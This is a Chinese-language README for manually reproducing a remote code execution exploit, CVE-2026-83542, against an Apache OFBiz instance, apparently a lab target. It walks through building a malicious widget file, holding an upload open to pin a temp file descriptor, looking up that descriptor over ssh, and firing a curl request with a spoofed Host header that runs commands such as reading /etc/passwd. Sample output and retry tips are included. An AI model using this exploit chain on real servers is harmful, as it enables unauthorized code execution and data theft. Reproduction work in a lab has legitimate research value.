# CVE-2026-83542 手工复现（Windows 本机打靶机 192.168.70.132:8443）

把本目录（manual-poc）下文件复制到工作目录后操作。前置：本机有 python（任意 3.x）和
curl.exe（Win10+ 自带），以及 ssh（Win10+ 自带，仅用于查 fd）。

## 1. 生成恶意 widget（当前目录产出 evil.xml）

```
python make_widget.py
```

## 2. 挂起上传（窗口 A，保持运行不要关）

```
python stage.py
:: 看到 "[*] widget 已暂存, socket 挂起中" 即可
```

原理：文件部分 >1MB 被落盘到靶机 runtime/tmp/upload_*.tmp；multipart 边界永不发送，
临时文件的 fd 随挂起的连接一直打开；尾部 4KB 换行把 XML 结尾顶出服务器缓冲。

## 3. 查暂存文件的 fd（窗口 B；等 ~10 秒落盘完成后执行）

```
ssh ubuntu@192.168.70.132 "echo ubuntu | sudo -S ls -l /proc/$(pgrep -f org.apache.ofbiz | head -1)/fd | grep upload_"
```

输出形如：`770 -> /home/ubuntu/ofbiz/runtime/tmp/upload_xxxx.tmp`，记住数字 770。

## 4. 触发（窗口 B）

先把查到的数字填进 body.json（替换 FDNUM，例如变成 `"file:/proc/thread-self/fd/770"`），然后：

```
curl.exe -k -X POST "https://192.168.70.132:8443/sfa/control/editPortalPageColumnWidth" -H "Host: 127.0.0.1:8443" -H "Content-Type: application/json" -d "@body.json" | findstr /C:"CVE-2026-83542-RCE-OUTPUT"
```

成功输出（HTML 实体转义属正常，明文即 uid=1000(ubuntu)...）：

```
CVE-2026-83542-RCE-OUTPUT&#x5b;uid&#x3d;1000&#x28;ubuntu&#x29; gid&#x3d;1000&#x28;ubuntu&#x29; ...
```

**没中就隔 5 秒原样再打一发**（首打要把 1.2MB XML 解析进缓存），实测第 1~2 发必中。

注意：
- 必须用 `curl.exe` 全名（PowerShell 里裸 `curl` 是 Invoke-WebRequest 别名）
- `-d "@body.json"` 的引号必须有（PowerShell 会把裸 `@body.json` 当成 splatting 运算符报错；用文件传 JSON 也顺便避免双引号被吞）
- `-H "Host: 127.0.0.1:8443"` 必须有，否则被 Host 头注入防护 500

## 换命令

编辑 make_widget.py 里的 `CMD`（如 `cat /etc/passwd`），重跑第 1、2 步，fd 会变，重查。

## 清理

窗口 A 里 Ctrl+C 停掉 stage.py；靶机上的残留可留可清：
`ssh ubuntu@192.168.70.132 "rm -f /home/ubuntu/ofbiz/runtime/tmp/upload_*"`
